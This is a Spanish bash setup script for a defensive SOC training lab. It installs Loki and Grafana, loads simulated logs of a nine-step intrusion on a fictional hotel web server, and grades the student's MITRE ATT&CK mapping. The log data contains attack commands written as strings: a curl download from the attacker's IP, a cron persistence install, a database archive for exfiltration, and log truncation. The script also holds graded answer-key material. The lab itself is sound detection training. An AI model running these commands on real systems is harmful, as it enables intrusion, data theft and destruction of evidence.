#!/usr/bin/env bash
# CYBERDO RD · Defensa y Detección · Laboratorio 1-2 (preparación)
# Consejo de seguridad: antes de ejecutar un script descargado, léelo. Este es corto y está comentado.
# Úsalo solo en tu propio entorno de práctica (Killercoda o tu máquina virtual).
set -uo pipefail
LECCION="1-2"
SEMILLA="${FLAG_SEED:-cyberdo-defensa-201}"   # el motor de CYBERDO pondrá una semilla distinta por estudiante
if [ "$(id -u)" -eq 0 ] && [ -n "${SUDO_USER:-}" ] && [ "${SUDO_USER}" != root ]; then ALUMNO="$SUDO_USER"; else ALUMNO="$(id -un)"; fi
CASA="$(getent passwd "$ALUMNO" | cut -d: -f6)"
GRUPO="$(id -gn "$ALUMNO")"
LAB="$CASA/labs/$LECCION"

# Valores reproducibles a partir de la semilla (misma semilla = mismo laboratorio y misma flag).
huella(){ printf '%s' "$SEMILLA|$LECCION|$*" | sha256sum | cut -c1-10; }
numero(){ local h; h=$(printf '%s' "$SEMILLA|$LECCION|$1" | sha256sum | cut -c1-7); echo $(( $2 + 16#$h % ($3 - $2 + 1) )); }
bandera(){ printf 'FLAG{%s_%s}' "$1" "$(huella "bandera|$1")"; }

ok(){   printf '\033[1;32m✔\033[0m %s\n' "$*"; }
mal(){  printf '\033[1;31m✘\033[0m %s\n' "$*"; }
info(){ printf '\033[1;34m›\033[0m %s\n' "$*"; }
requiere_root(){
  if [ "$(id -u)" -ne 0 ]; then
    mal "Este laboratorio necesita permisos de administrador."
    info "Vuelve a ejecutarlo terminando el comando en: | sudo bash"
    exit 1
  fi
}
del_alumno(){ chown -R "$ALUMNO:$GRUPO" "$@"; }
instalar_herramientas(){ # instalar_herramientas comando:paquete ...
  local faltan=() p
  for p in "$@"; do command -v "${p%%:*}" >/dev/null 2>&1 || faltan+=("${p##*:}"); done
  [ ${#faltan[@]} -eq 0 ] && return 0
  info "Instalando ${faltan[*]} (puede tardar un minuto)…"
  DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "${faltan[@]}" >/dev/null 2>&1 \
    || { mal "No se pudieron instalar: ${faltan[*]}. Revisa tu conexión y vuelve a ejecutar el setup."; exit 1; }
}

# ---------------------------------------------------------------
# El SIEM del laboratorio: Grafana Loki (guarda y busca registros) + Grafana (la pantalla).
# Se instala desde el repositorio oficial de Grafana (apt.grafana.com) y corre como el usuario «siem»,
# sin privilegios. Grafana:  http://localhost:3000  (en español y sin contraseña: entras directo)
# Loki: http://localhost:3100   ·   desde la terminal: logcli query '{job="auth"}'
SIEM_DIR=/var/lib/cyberdo-siem
SOC_LIB=/usr/local/lib/cyberdo/soc
export LOKI_ADDR=http://localhost:3100

instalar_siem(){
  instalar_herramientas curl:curl gpg:gpg python3:python3 jq:jq
  if ! command -v loki >/dev/null || ! command -v logcli >/dev/null || [ ! -x /usr/share/grafana/bin/grafana ]; then
    info "Instalando el SIEM del laboratorio (Grafana Loki + Grafana). La primera vez tarda 1–2 minutos…"
    mkdir -p /etc/apt/keyrings
    curl -fsSL https://apt.grafana.com/gpg.key | gpg --dearmor --yes -o /etc/apt/keyrings/grafana.gpg \
      || { mal "No pude descargar la llave del repositorio de Grafana. Revisa la conexión."; exit 1; }
    echo "deb [signed-by=/etc/apt/keyrings/grafana.gpg] https://apt.grafana.com stable main" > /etc/apt/sources.list.d/grafana.list
    DEBIAN_FRONTEND=noninteractive apt-get update -qq >/dev/null 2>&1
    DEBIAN_FRONTEND=noninteractive apt-get install -y -qq loki logcli grafana >/dev/null 2>&1 \
      || { mal "No se pudo instalar Loki/Grafana. Vuelve a ejecutar el setup."; exit 1; }
  fi
  id siem >/dev/null 2>&1 || useradd --system --home-dir "$SIEM_DIR" --shell /usr/sbin/nologin siem
  [ -x /usr/local/bin/siem ] && /usr/local/bin/siem parar >/dev/null 2>&1
  rm -rf "$SIEM_DIR"; mkdir -p "$SIEM_DIR"/{loki,grafana/data,grafana/logs,grafana/plugins,prov/datasources,prov/dashboards,prov/plugins,prov/alerting,tableros} "$SOC_LIB"
  cat > "$SIEM_DIR/loki.yml" <<YML
auth_enabled: false
server: { http_listen_port: 3100, grpc_listen_port: 9096, log_level: warn }
common:
  instance_addr: 127.0.0.1
  path_prefix: $SIEM_DIR/loki
  storage: { filesystem: { chunks_directory: $SIEM_DIR/loki/chunks, rules_directory: $SIEM_DIR/loki/rules } }
  replication_factor: 1
  ring: { kvstore: { store: inmemory } }
schema_config:
  configs: [ { from: 2020-10-24, store: tsdb, object_store: filesystem, schema: v13, index: { prefix: index_, period: 24h } } ]
limits_config: { reject_old_samples: false, max_query_lookback: 0s, max_entries_limit_per_query: 20000 }
query_range: { results_cache: { cache: { embedded_cache: { enabled: true, max_size_mb: 50 } } } }
analytics: { reporting_enabled: false }
YML
  # Solo el plugin de Loki: los demás (Azure, MySQL, Elastic…) arrancan procesos y gastan ~400 MB.
  local apagar
  apagar=$(find /usr/share/grafana -name plugin.json -exec python3 -c 'import json,sys;d=json.load(open(sys.argv[1]));print(d["id"]) if d.get("backend") and d.get("executable") else None' {} \; 2>/dev/null | grep -vx loki | sort -u | paste -sd, -)
  cat > "$SIEM_DIR/grafana.ini" <<INI
[paths]
data = $SIEM_DIR/grafana/data
logs = $SIEM_DIR/grafana/logs
plugins = $SIEM_DIR/grafana/plugins
provisioning = $SIEM_DIR/prov
[server]
http_port = 3000
[auth.anonymous]
enabled = true
org_role = Editor
[auth]
disable_login_form = true
[security]
admin_password = $(huella grafana-admin)
[analytics]
reporting_enabled = false
check_for_updates = false
check_for_plugin_updates = false
[news]
news_feed_enabled = false
[plugins]
disable_plugins = $apagar
[date_formats]
default_timezone = America/Santo_Domingo
[users]
default_theme = dark
default_language = es-ES
[log]
level = warn
INI
  cat > "$SIEM_DIR/prov/datasources/loki.yml" <<YML
apiVersion: 1
datasources:
  - { name: Loki, uid: loki, type: loki, url: http://localhost:3100, access: proxy, isDefault: true, jsonData: { maxLines: 5000 } }
YML
  cat > "$SIEM_DIR/prov/dashboards/tableros.yml" <<YML
apiVersion: 1
providers:
  - { name: soc-caribe, folder: SOC Caribe, type: file, options: { path: $SIEM_DIR/tableros } }
YML
  cat > /usr/local/bin/siem <<'SIEM'
#!/usr/bin/env bash
# siem arrancar | parar | reiniciar | estado   ·   el SIEM del laboratorio (Loki + Grafana)
D=/var/lib/cyberdo-siem
listo(){ for _ in $(seq 1 90); do curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && return 0; sleep 1; done; return 1; }
parar(){ pkill -u siem -x loki 2>/dev/null; pkill -u siem -f 'grafana server' 2>/dev/null; sleep 1; pkill -9 -u siem 2>/dev/null; true; }
arrancar(){
  curl -sf http://localhost:3100/ready >/dev/null && curl -sf http://localhost:3000/api/health >/dev/null && { echo "✔ El SIEM ya está funcionando"; return 0; }
  parar
  # Totalmente desligados de la terminal (si heredan su salida, un «setup | tail» nunca termina).
  setsid runuser -u siem -- loki -config.file="$D/loki.yml" </dev/null >"$D/loki.log" 2>&1 &
  ( cd /usr/share/grafana && exec setsid runuser -u siem -- /usr/share/grafana/bin/grafana server --homepath /usr/share/grafana --config "$D/grafana.ini" ) </dev/null >"$D/grafana.log" 2>&1 &
  if listo; then echo "✔ SIEM funcionando · Grafana: http://localhost:3000 · Loki: http://localhost:3100"
  else echo "✘ El SIEM no arrancó. Últimas líneas:"; tail -n 5 "$D/loki.log" "$D/grafana.log"; return 1; fi
}
case "${1:-estado}" in
  arrancar) arrancar ;;
  parar) parar; echo "SIEM detenido" ;;
  reiniciar) parar; arrancar ;;
  estado) curl -sf http://localhost:3100/ready >/dev/null && echo "✔ Loki responde (puerto 3100)" || echo "✘ Loki no responde"
          curl -sf http://localhost:3000/api/health >/dev/null && echo "✔ Grafana responde (puerto 3000)" || echo "✘ Grafana no responde" ;;
  *) echo "Uso: siem arrancar | parar | reiniciar | estado"; exit 2 ;;
esac
SIEM
  chmod 755 /usr/local/bin/siem
  instalar_soc_py
  chown -R siem:siem "$SIEM_DIR"
  /usr/local/bin/siem arrancar >/dev/null 2>&1 || { mal "El SIEM no arrancó:"; tail -n 8 "$SIEM_DIR"/loki.log "$SIEM_DIR"/grafana.log; exit 1; }
  grep -q LOKI_ADDR /etc/profile.d/cyberdo-siem.sh 2>/dev/null || echo 'export LOKI_ADDR=http://localhost:3100' > /etc/profile.d/cyberdo-siem.sh
}

# ---------------------------------------------------------------
# soc.py: genera los registros de cada caso (con horas reales, relativas a «ahora»), los deja como
# archivos de evidencia en ~/labs/<lección>/evidencias/ y los envía a Loki con su hora original.
# El ataque es SIMULADO: el laboratorio escribe lo que habría dejado; tú solo lo investigas y lo detectas.
instalar_soc_py(){
  cat > "$SOC_LIB/soc.py" <<'PY'
# soc.py · utilidades del SOC Caribe (CYBERDO RD · defensa-201). Sin dependencias externas.
import json, os, time, urllib.request, datetime as dt

LOKI = os.environ.get("LOKI_ADDR", "http://localhost:3100")
ZONA = dt.timezone(dt.timedelta(hours=-4), "AST")   # República Dominicana: UTC-4 todo el año

class Caso:
    """Un caso: una lista de eventos (segundo relativo, etiquetas, línea). inicio = hace `atras` segundos."""
    def __init__(self, atras=3 * 3600):
        self.t0 = time.time() - atras
        self.eventos = []          # (epoch, etiquetas(dict), línea, archivo)
    def hora(self, seg): return dt.datetime.fromtimestamp(self.t0 + seg, ZONA)
    def add(self, seg, etiquetas, linea, archivo=None):
        self.eventos.append((self.t0 + seg, dict(etiquetas), linea, archivo)); return linea
    # Formatos reales
    def syslog(self, seg, host, prog, pid, msg, archivo=None, **et):
        """Línea de syslog. job="auth" (por defecto) va a auth.log; cualquier otro job, a syslog."""
        h = self.hora(seg)
        linea = f"{h:%b} {h.day:2d} {h:%H:%M:%S} {host} {prog}{f'[{pid}]' if pid else ''}: {msg}"
        et = {"job": "auth", "host": host, **et}
        return self.add(seg, et, linea, archivo or f"{host}/{'auth.log' if et['job'] == 'auth' else 'syslog'}")
    def nginx(self, seg, host, ip, metodo, ruta, estado, bytes_=512, agente="Mozilla/5.0", ref="-", **et):
        h = self.hora(seg)
        linea = f'{ip} - - [{h:%d/%b/%Y:%H:%M:%S %z}] "{metodo} {ruta} HTTP/1.1" {estado} {bytes_} "{ref}" "{agente}"'
        return self.add(seg, {"job": "nginx", "host": host, **et}, linea, f"{host}/access.log")
    def json_evento(self, seg, etiquetas, datos, archivo):
        datos = {"@timestamp": self.hora(seg).isoformat(timespec="milliseconds"), **datos}
        return self.add(seg, etiquetas, json.dumps(datos, ensure_ascii=False), archivo)
    def escribir(self, carpeta):
        """Deja cada archivo de evidencia ordenado por hora."""
        por = {}
        for ts, et, linea, arch in sorted(self.eventos, key=lambda e: e[0]):
            if arch: por.setdefault(arch, []).append(linea)
        for arch, lineas in por.items():
            ruta = os.path.join(carpeta, arch); os.makedirs(os.path.dirname(ruta), exist_ok=True)
            with open(ruta, "w") as f: f.write("\n".join(lineas) + "\n")
    def enviar(self):
        """Empuja todo a Loki (API /loki/api/v1/push), agrupado por etiquetas."""
        flujos = {}
        for ts, et, linea, _ in sorted(self.eventos, key=lambda e: e[0]):
            clave = tuple(sorted(et.items()))
            flujos.setdefault(clave, []).append([str(int(ts * 1e9)), linea])
        cuerpo = {"streams": [{"stream": dict(k), "values": v} for k, v in flujos.items()]}
        r = urllib.request.Request(LOKI + "/loki/api/v1/push", json.dumps(cuerpo).encode(), {"Content-Type": "application/json"})
        with urllib.request.urlopen(r, timeout=20) as resp: assert resp.status in (200, 204)
        return sum(len(v) for v in flujos.values())
    def rango(self, margen=600):
        ts = [e[0] for e in self.eventos]; return min(ts) - margen, max(ts) + margen

def consultar(q, desde, hasta, limite=10000):
    """Consulta LogQL sobre un rango. Devuelve ('streams', [líneas]) o ('matrix'/'vector', resultado)."""
    import urllib.parse
    url = LOKI + "/loki/api/v1/query_range?" + urllib.parse.urlencode(
        {"query": q, "start": int(desde * 1e9), "end": int(hasta * 1e9), "limit": limite, "direction": "forward", "step": "60s"})
    with urllib.request.urlopen(url, timeout=30) as r: d = json.load(r)["data"]
    if d["resultType"] == "streams":
        return "streams", [v[1] for s in d["result"] for v in s["values"]]
    return d["resultType"], d["result"]
PY
  chmod 644 "$SOC_LIB/soc.py"
}

# caso ID <<'PY' … PY  →  corre el generador del caso (Python, con `from soc import *`), deja las evidencias
# en ~/labs/<id>/evidencias/, las envía a Loki y guarda el rango de tiempo (para el comprobador).
caso(){
  mkdir -p "$LAB/evidencias"
  { echo "import sys, json; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "SEMILLA, LECCION = '$SEMILLA', '$LECCION'"
    cat
    echo "c.escribir('$LAB/evidencias'); n = c.enviar(); d, h = c.rango()"
    echo "json.dump({'desde': d, 'hasta': h, **(globals().get('ESPERADO') or {})}, open('$SIEM_DIR/rango-$LECCION.json', 'w'))"
    echo "print(n)"
  } > "$SIEM_DIR/caso-$LECCION.py"
  local n; n="$(python3 "$SIEM_DIR/caso-$LECCION.py")" || { mal "No pude cargar los registros del caso en el SIEM"; exit 1; }
  chmod 644 "$SIEM_DIR/rango-$LECCION.json"; rm -f "$SIEM_DIR/caso-$LECCION.py"
  ok "$n eventos cargados en el SIEM"
}

# comprobador_regla ID FLAG ARCHIVO <<'PY' … PY  →  /usr/local/bin/comprobar-ID: lee la consulta del alumno
# (~/labs/<id>/ARCHIVO), la ejecuta en Loki sobre el rango del caso y corre las pruebas del bloque PY.
# Dentro del bloque: tipo, res = correr(q) · lineas_de(res) · ok()/mal() · ATAQUE / NORMAL (listas que define el bloque).
comprobador_regla(){
  local destino="/usr/local/bin/comprobar-$1"
  { echo '#!/usr/bin/env python3'
    echo "# comprobar-$1 · ejecuta tu consulta en el SIEM y revisa si atrapa el ataque sin falsos positivos."
    echo "import sys, json, os, re; sys.path.insert(0, '$SOC_LIB'); from soc import *"
    echo "FLAG = '$2'; ARCHIVO = os.path.expanduser('$LAB/$3'); LECCION = '$1'"
    cat <<'PY'
fallos = 0
def ok(t): print("\033[1;32m✔\033[0m", t)
def mal(t):
    global fallos; fallos += 1; print("\033[1;31m✘\033[0m", t)
try:
    q = "\n".join(l for l in open(ARCHIVO).read().splitlines() if not l.strip().startswith("#")).strip()
except FileNotFoundError:
    print(f"✘ No encuentro {ARCHIVO}. Escribe ahí tu consulta y vuelve a ejecutar."); sys.exit(1)
if not q: print(f"✘ {ARCHIVO} está vacío: escribe tu consulta (las líneas con # no cuentan)."); sys.exit(1)
R = json.load(open(f"/var/lib/cyberdo-siem/rango-{LECCION}.json"))
def correr(consulta=None):
    try: return consultar(consulta or q, R["desde"], R["hasta"])
    except urllib.error.HTTPError as e:
        print("✘ Loki rechazó la consulta:", e.read().decode(errors="ignore")[:300]); sys.exit(1)
    except OSError as e:
        print("✘ El SIEM no responde. Prueba: siem arrancar"); sys.exit(1)
import urllib.error
print("Tu consulta:", q, "\n")
def final():
    print()
    if fallos == 0: print("\033[1;32m¡Eso es! Tu regla atrapa el ataque y no molesta con falsos positivos.\033[0m\nFlag de detección:", FLAG)
    else: print(f"Todavía hay {fallos} prueba(s) sin pasar. Ajusta la consulta y vuelve a ejecutar comprobar-{LECCION}."); sys.exit(1)
PY
    cat
    echo 'final()'
  } > "$destino"
  chmod 755 "$destino"
}

# ---------------------------------------------------------------
# Laboratorio 1.2 · Ponle nombre a cada paso
# Una intrusión completa (simulada) en hotel-web01, de punta a punta. El estudiante encuentra los
# nueve pasos en el SIEM y le pone a cada uno su técnica de MITRE ATT&CK (v20).
requiere_root
instalar_siem
IP_ATACANTE="45.148.$(numero red 10 120).$(numero ip 2 250)"
CUENTAS=(reservas eventos contabilidad)
CUENTA="${CUENTAS[$(numero cuenta 0 2)]}"
ARCHIVOS=(.cache-img .tmp-sess .thumbs .old-css .bk-assets)
ARCH="${ARCHIVOS[$(numero arch 0 4)]}"
FLAG_MAPA="$(bandera cadena_completa)"
mkdir -p "$LAB"
caso <<PY
import random
r = random.Random(SEMILLA + LECCION)
c = Caso(atras=2 * 3600)
H, CLI, ATK, CUENTA = "hotel-web01", "hotel-bahia", "$IP_ATACANTE", "$CUENTA"
puerto = lambda: r.randint(40000, 65000)
sudo = lambda seg, u, cmd: c.syslog(seg, H, "sudo", None, f"{u:>9} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND={cmd}", cliente=CLI)
# --- Lo normal: cron, el administrador con su llave, huéspedes reservando
for seg in range(0, 7000, 600):
    c.syslog(seg + r.randint(0, 50), H, "CRON", r.randint(2000, 9000), "pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)", cliente=CLI)
for seg in (500, 4200):
    c.syslog(seg, H, "sshd", r.randint(2000, 9000), f"Accepted publickey for admin from 10.20.0.5 port {puerto()} ssh2: ED25519 SHA256:q3Vx0bH1cK9mRw2Lr7aY5nE8tJ4uZ6pW1sD0fG2hI3k", cliente=CLI)
    sudo(seg + 40, "admin", "/usr/bin/systemctl reload nginx")
for k in range(120):
    c.nginx(r.randint(0, 7000), H, f"190.167.{r.randint(1,254)}.{r.randint(1,254)}", "GET",
            r.choice(["/", "/habitaciones", "/reservar", "/img/playa.jpg", "/contacto", "/css/estilo.css"]), 200, r.randint(800, 9000), cliente=CLI)
PASOS = {}
# E1 · Reconocimiento: barrido de rutas con una lista de palabras (todo 404 salvo la portada)
rutas = ["/", "/admin", "/login", "/wp-login.php", "/.env", "/backup", "/old", "/test", "/api", "/uploads", "/phpinfo.php", "/config"]
for k, ruta in enumerate(rutas * 3):
    c.nginx(1500 + k, H, ATK, "GET", ruta, 200 if ruta == "/" else 404, 153, "Mozilla/5.0 (compatible; dirbuster)", cliente=CLI)
PASOS["E1"] = 1500
# E2 · Rociado de contraseñas: UNA contraseña contra muchos usuarios
usuarios = ["root", "admin", "gerente", "soporte", "web", "recepcion", "ventas", "info", "test", "eventos", "reservas", "contabilidad"]
seg = 2400
for u in usuarios:
    if u == CUENTA: continue
    c.syslog(seg, H, "sshd", 3000 + seg % 997, f"Failed password for {'' if u in ('root', 'admin', 'recepcion', CUENTA, 'eventos', 'reservas', 'contabilidad') else 'invalid user '}{u} from {ATK} port {puerto()} ssh2", cliente=CLI)
    seg += 5
PASOS["E2"] = 2400
# E3 · La contraseña funcionó en una cuenta real
c.syslog(2470, H, "sshd", 3311, f"Accepted password for {CUENTA} from {ATK} port {puerto()} ssh2", cliente=CLI)
c.syslog(2470, H, "sshd", 3311, f"pam_unix(sshd:session): session opened for user {CUENTA}(uid=1004) by {CUENTA}(uid=0)", cliente=CLI)
PASOS["E3"] = 2470
# E4 · Descubrimiento: qué cuentas hay
sudo(2530, CUENTA, "/usr/bin/cat /etc/passwd"); PASOS["E4"] = 2530
# E5 · Trae su herramienta desde fuera
sudo(2600, CUENTA, f"/usr/bin/curl -s -o /tmp/.s http://{ATK}:8080/s"); PASOS["E5"] = 2600
# E6 · Persistencia: una tarea de cron que vuelve a llamar a casa
sudo(2680, CUENTA, "/usr/bin/crontab /tmp/.s")
c.syslog(2680, H, "crontab", 3390, "(root) REPLACE (root)", cliente=CLI); PASOS["E6"] = 2680
# E7 · Recolecta: empaqueta la base de datos de reservas dentro de la web
sudo(3300, CUENTA, "/usr/bin/tar czf /var/www/html/$ARCH.tgz /var/backups/reservas.sql"); PASOS["E7"] = 3300
# E8 · Se la lleva por HTTP, desde su propia IP
c.nginx(3420, H, ATK, "GET", "/$ARCH.tgz", 200, 48211337, "curl/8.5.0", cliente=CLI); PASOS["E8"] = 3420
# E9 · Borra sus huellas del servidor (pero el SIEM ya tiene la copia)
sudo(3600, CUENTA, "/usr/bin/truncate -s 0 /var/log/auth.log /var/log/nginx/access.log"); PASOS["E9"] = 3600
# El mapa que llena el estudiante: solo la hora de cada paso
with open("$LAB/mapa.txt", "w") as f:
    f.write("# Intrusión en hotel-web01 · al lado de cada paso escribe el ID de su técnica (por ejemplo T1595)\n")
    f.write("# Las técnicas candidatas están en ~/labs/1-2/tecnicas.txt (sobran algunas).\n")
    for e, s in PASOS.items():
        f.write(f"{e}  {c.hora(s):%H:%M:%S}  ?\n")
PY
CLAVE="$(printf '%s' "T1595 T1110 T1078 T1087 T1105 T1053 T1560 T1048 T1685" | sha256sum | cut -c1-16)"
cat > /usr/local/bin/comprobar-1-2 <<PY
#!/usr/bin/env python3
# comprobar-1-2 · revisa tu mapa de la intrusión con MITRE ATT&CK.
import os, re, sys, hashlib
ARCHIVO = os.path.expanduser("$LAB/mapa.txt")
try: texto = open(ARCHIVO).read()
except FileNotFoundError: print("✘ No encuentro", ARCHIVO); sys.exit(1)
ids = {}
for l in texto.splitlines():
    l = l.split("#")[0]
    m = re.match(r"\s*(E[1-9])\b.*?\b(T\d{4})(?:\.\d{3})?\b", l, re.I)
    if m: ids[m.group(1).upper()] = m.group(2).upper()
falta = [f"E{i}" for i in range(1, 10) if f"E{i}" not in ids]
if falta: print("✘ Falta el ID de técnica (Txxxx) en:", ", ".join(falta)); sys.exit(1)
dado = " ".join(ids[f"E{i}"] for i in range(1, 10))
if hashlib.sha256(dado.encode()).hexdigest()[:16] == "$CLAVE":
    print("\033[1;32m✔ Los nueve pasos tienen su técnica correcta. Ya puedes contar la intrusión en el idioma de ATT&CK.\033[0m")
    print("Flag del mapa:", "$FLAG_MAPA")
else:
    print("✘ Al menos un paso no tiene la técnica correcta.")
    print("  Busca la línea de cada hora en el SIEM y pregúntate: ¿qué QUERÍA lograr el atacante con eso? Esa es la táctica.")
    sys.exit(1)
PY
chmod 755 /usr/local/bin/comprobar-1-2
cat > "$LAB/tecnicas.txt" <<'TXT'
Técnicas candidatas (MITRE ATT&CK Enterprise v20). Sobran algunas.

  ID         Técnica                                          Táctica (lo que quiere lograr)
  T1021      Remote Services                                  Lateral Movement · moverse a otro equipo
  T1048      Exfiltration Over Alternative Protocol           Exfiltration · sacar datos
  T1053      Scheduled Task/Job (cron)                        Persistence · quedarse
  T1078      Valid Accounts                                   Initial Access · entrar
  T1087      Account Discovery                                Discovery · conocer el sistema
  T1105      Ingress Tool Transfer                            Command and Control · traer herramientas
  T1110      Brute Force (incluye Password Spraying)          Credential Access · conseguir credenciales
  T1136      Create Account                                   Persistence · quedarse
  T1190      Exploit Public-Facing Application                Initial Access · entrar
  T1486      Data Encrypted for Impact                        Impact · dañar
  T1560      Archive Collected Data                           Collection · reunir lo que se llevará
  T1595      Active Scanning (incluye Wordlist Scanning)      Reconnaissance · conocer al objetivo
  T1685      Disable or Modify Tools (incluye borrar logs)    Defense Impairment · cegar a la defensa

Cada técnica tiene su página: https://attack.mitre.org/techniques/T1595/
TXT
cat > "$LAB/mision.txt" <<TXT
Laboratorio 1.2 · Ponle nombre a cada paso                SOC Caribe · lunes, tarde

El nivel 2 confirmó una intrusión en hotel-web01 (Hotel Bahía Samaná) y te pide el mapa
del ataque en lenguaje MITRE ATT&CK para el informe.

1. En ~/labs/1-2/mapa.txt tienes las horas de los 9 pasos (E1 a E9).
2. Busca en el SIEM qué pasó a cada hora. Empieza por la IP del atacante:
      {host="hotel-web01"} |= "LA_IP"           (Grafana → Explorar → Code → «Últimas 3 horas»)
   ¿No sabes la IP? Busca los fallos de contraseña o los errores 404 de la web.
   Una vez dentro, el atacante trabaja con sudo y su usuario:   {host="hotel-web01"} |= "sudo"
3. Para cada paso pregúntate qué QUERÍA lograr (la táctica) y elige la técnica en
   ~/labs/1-2/tecnicas.txt. Escribe el ID al lado de cada paso y ejecuta:   comprobar-1-2

Nota: el atacante vació auth.log y access.log del servidor (paso E9)... pero el SIEM ya tenía la copia.
TXT
del_alumno "$CASA/labs"
ok "Laboratorio 1.2 listo · Grafana: http://localhost:3000"
info "Empieza con: cat ~/labs/1-2/mision.txt"
